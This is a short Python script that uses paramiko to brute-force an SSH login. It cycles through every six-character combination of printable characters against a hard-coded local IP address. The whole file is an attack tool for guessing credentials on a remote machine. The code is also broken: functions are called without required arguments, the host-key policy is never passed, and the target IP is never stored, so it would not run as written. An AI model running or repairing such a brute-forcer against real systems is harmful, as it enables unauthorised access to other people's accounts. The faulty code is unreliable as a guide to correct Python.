import itertools as it
import string
from utils import timefunc

import paramiko

#creating a temporary user to test 
def create_client(ip, username, password):
    client = paramiko.SSHClient()
    client_policy = paramiko.AutoAddPolicy()
    client.set_missing_host_key_policy()
    return client

#defining the class for the brute force
class Brutes:
    #initializing the variables
    def __init__(self, charset, length, ip):
        self.charset = charset
        self.length = length

    @timefunc
    def crackit(self, username, pa):
        client = create_client()
        #the following code allows to try the combination, check it, then close the temp client and start again
        for guess in self.guesses:
            client = create_client()
            try:
                client.connect(self.ip, username=username, password=guess, timeout=0.05)
                return guess
            except:
                pass
            finally:
                client.close()

    @property
    def guesses(self):
        for guess in it.product(self.charset, repeat=self.length):
            yield ''.join(guess)

@timefunc
def main():
    #make sure to set the appropriate characters for the password being broken
    #search for strings python module to see the global variants
    #default that does all of them "string.printable"
    charset = string.printable
    ip = '192.168.1.162'
    brute = Brutes(charset, 6, ip)
    password = brute.crackit()
    if password:
        print('Found {}'.format(password))


if __name__ == '__main__':
    main()